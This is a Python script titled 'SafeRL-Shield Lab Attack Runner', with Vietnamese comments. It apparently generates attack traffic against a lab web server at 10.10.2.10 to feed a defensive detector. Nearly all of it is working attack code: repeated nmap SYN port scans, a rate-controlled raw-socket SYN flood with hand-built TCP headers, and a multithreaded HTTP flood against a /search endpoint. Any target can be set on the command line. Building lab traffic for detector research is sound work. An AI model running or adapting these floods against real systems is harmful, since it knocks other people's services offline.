import argparse
import random
import subprocess
import time
import urllib.request
from concurrent.futures import ThreadPoolExecutor


def run_port_scan(target: str, duration: int, ports: str):
    """Port Scan lặp lại bằng nmap trong khoảng thời gian duration."""
    print(f"[PORT_SCAN] Target={target} | Ports={ports} | Duration={duration}s")
    end_time = time.time() + duration
    rounds = 0
    while time.time() < end_time:
        rounds += 1
        cmd = ["nmap", "-sS", "-T4", "-Pn", "-p", ports, target]
        subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if time.time() < end_time:
            time.sleep(1.0)
    print(f"[PORT_SCAN] Hoàn tất {rounds} lượt quét.")


def _tcp_checksum(src_ip: bytes, dst_ip: bytes, tcp_hdr: bytes) -> int:
    import struct
    pseudo = struct.pack("!4s4sBBH", src_ip, dst_ip, 0, 6, len(tcp_hdr))
    data = pseudo + tcp_hdr
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack(f"!{len(data)//2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def run_syn_flood(target: str, port: int, duration: int, rate: int):
    """SYN Flood có kiểm soát tốc độ (gói/giây) bằng raw TCP socket (khởi động <0.1s, nhẹ CPU)."""
    import socket
    import struct

    print(f"[SYN_FLOOD] Target={target}:{port} | Rate~{rate} pkt/s | Duration={duration}s", flush=True)
    # Determine local source IP toward target
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    probe.connect((target, port))
    src_ip_str = probe.getsockname()[0]
    probe.close()

    src_ip = socket.inet_aton(src_ip_str)
    dst_ip = socket.inet_aton(target)
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)

    end_time = time.time() + duration
    interval = 1.0 / max(1, rate)
    sent = 0

    try:
        while time.time() < end_time:
            t0 = time.perf_counter()
            sport = random.randint(1024, 65535)
            seq = random.randint(0, 2**32 - 1)
            # TCP header: sport, dport, seq, ack=0, offset=5 (20B), flags=SYN (0x02), win=64240, cksum=0, urg=0
            tcp_hdr_no_cksum = struct.pack("!HHLLBBHHH", sport, port, seq, 0, (5 << 4), 0x02, 64240, 0, 0)
            cksum = _tcp_checksum(src_ip, dst_ip, tcp_hdr_no_cksum)
            tcp_hdr = struct.pack("!HHLLBBHHH", sport, port, seq, 0, (5 << 4), 0x02, 64240, cksum, 0)
            try:
                sock.sendto(tcp_hdr, (target, 0))
                sent += 1
            except OSError:
                pass
            elapsed = time.perf_counter() - t0
            if elapsed < interval:
                time.sleep(interval - elapsed)
    finally:
        sock.close()

    print(f"[SYN_FLOOD] Đã gửi tổng cộng {sent} gói SYN.", flush=True)


def run_http_flood(target: str, port: int, duration: int, concurrency: int):
    """HTTP Flood đa luồng nhắm vào endpoint /search (nặng nhất trên FastAPI)."""
    url = f"http://{target}:{port}/search?q=network"
    print(f"[HTTP_FLOOD] URL={url} | Workers={concurrency} | Duration={duration}s")
    end_time = time.time() + duration
    stats = {"ok": 0, "fail": 0}

    def worker():
        while time.time() < end_time:
            try:
                with urllib.request.urlopen(url, timeout=2) as resp:
                    resp.read()
                    stats["ok"] += 1
            except Exception:
                stats["fail"] += 1

    with ThreadPoolExecutor(max_workers=concurrency) as pool:
        futures = [pool.submit(worker) for _ in range(concurrency)]
        for f in futures:
            f.result()

    print(f"[HTTP_FLOOD] Hoàn tất | Thành công: {stats['ok']} | Lỗi/Timeout: {stats['fail']}")


def main():
    parser = argparse.ArgumentParser(description="SafeRL-Shield Lab Attack Runner")
    parser.add_argument("--type", required=True, choices=["port_scan", "syn_flood", "http_flood"])
    parser.add_argument("--target", default="10.10.2.10", help="IP Web Server")
    parser.add_argument("--port", type=int, default=80, help="Cổng đích (cho syn_flood/http_flood)")
    parser.add_argument("--ports", default="1-1000", help="Dải cổng (cho port_scan)")
    parser.add_argument("--duration", type=int, default=30, help="Thời gian chạy (giây)")
    parser.add_argument("--rate", type=int, default=50, help="Số gói/giây (cho syn_flood)")
    parser.add_argument("--concurrency", type=int, default=20, help="Số luồng (cho http_flood)")
    args = parser.parse_args()

    if args.type == "port_scan":
        run_port_scan(args.target, args.duration, args.ports)
    elif args.type == "syn_flood":
        run_syn_flood(args.target, args.port, args.duration, args.rate)
    elif args.type == "http_flood":
        run_http_flood(args.target, args.port, args.duration, args.concurrency)


if __name__ == "__main__":
    main()
